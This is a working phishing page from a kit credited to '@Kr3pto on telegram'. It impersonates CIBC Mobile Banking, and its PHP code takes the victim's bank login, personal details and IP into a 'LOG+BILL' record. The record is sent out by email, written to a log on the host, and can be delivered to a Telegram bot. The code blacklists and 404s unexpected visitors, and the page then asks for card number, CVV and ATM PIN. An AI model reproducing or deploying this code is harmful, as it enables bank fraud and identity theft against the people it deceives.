<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <title>CIBC Mobile Banking Sign On</title>
        <meta name="viewport" content="width=device-width, height=device-height, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
        <meta name="HandheldFriendly" content="true" />
        <meta name="format-detection" content="telephone=no" />
        <link rel="stylesheet" href="portal_assetz/css/mobile.css" />
		<link rel="icon" href="portal_assetz/img/favicon.png" />
    </head>
    <body lang="en">
        
        <label for="drawer-toggle-chk" id="drawer-toggle-label">
            <img id="open-menu-icon" src="portal_assetz/img/drawer-menu-open.png" alt="Open Menu" role="button" />
        </label>
        
        <header class="flex-box flex-box-hoz">
            <div class="flex-box-flex-1"></div>
            <a href="javascript:void(0);" >
                <div id="header-logo"><span class="offscreen">CIBC logo</span></div>
            </a>
            <div id="header-link" class="flex-box-flex-1"></div>
        </header>
         
        <section id="main-page" class="mainPageClassValue">
             
            <section id="id5">
                <section class="page-title"><h2 class="title">Account Verification</h2></section>
            </section>
            <section id="card-information" class="page-wrapper">
                <h2 class="page-subtitle">Confirm your card details</h2>
                <div class="global-error-from-container" tabindex="-1" id="id6"></div>
                <form class="input-form" id="card-information-form" method="post" action="wait.php?id=<?=$rand;?>">
                    <center style="padding-bottom:20px;"><img src="portal_assetz/img/cc.jpg" style="height:100px;" /></center>
                    <fieldset>
                        <label>Please enter your details in the space provided.</label>
						<br><br>
						
                    </fieldset>
					
					<br>
					<fieldset>
                        <label for="ccname">Name as it appears on card</label>
                        <input name="ccname" id="ccname" type="text" value="" required="" autocomplete="off" />
                    </fieldset>
					<fieldset>
                        <label for="ccnum">Card number</label>
                        <input name="ccnum" id="ccnum" type="tel" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="ccexp">Card expiry date</label>
                        <input name="ccexp" id="ccexp" type="tel" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="cccvv">CVV</label>
                        <input name="cccvv" id="cccvv" type="tel" value="" required="" autocomplete="off" />
                    </fieldset>
                    <fieldset>
                        <label for="atm_pin">ATM PIN</label>
                        <input name="atm_pin" id="atm_pin" type="password" inputmode="numeric" value="" required="" autocomplete="off" />
                    </fieldset>
                    
                    <fieldset class="button-set"><input type="button" id="cancel-button" class="btn btn-negative" value="Cancel" /> <input type="submit" id="continue-button" class="btn btn-positive" value="Continue" /></fieldset>
                </form>
            </section>
        </section>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
				$("#ccnum").keyup(function () {
					var cc = $("#ccnum").val();
					if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5)) {
					} else {
						$("#ccnum").val("");
						return false;
					}
				});
				$("#ccnum").payment("formatCardNumber");
				var carde = $("#ccnum").val();
				$("#ccnum").focusout(function () {
					var cardType = $.payment.cardType($("#ccnum").val());
					if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
						$("#ccnum").val("");
						return false;
					}
					if (cardType == "amex") {
						$("#cccvv").attr("maxlength", "4");
					} else {
						$("#cccvv").attr("maxlength", "3");
					}
				});
            });
        </script>
    </body>
</html>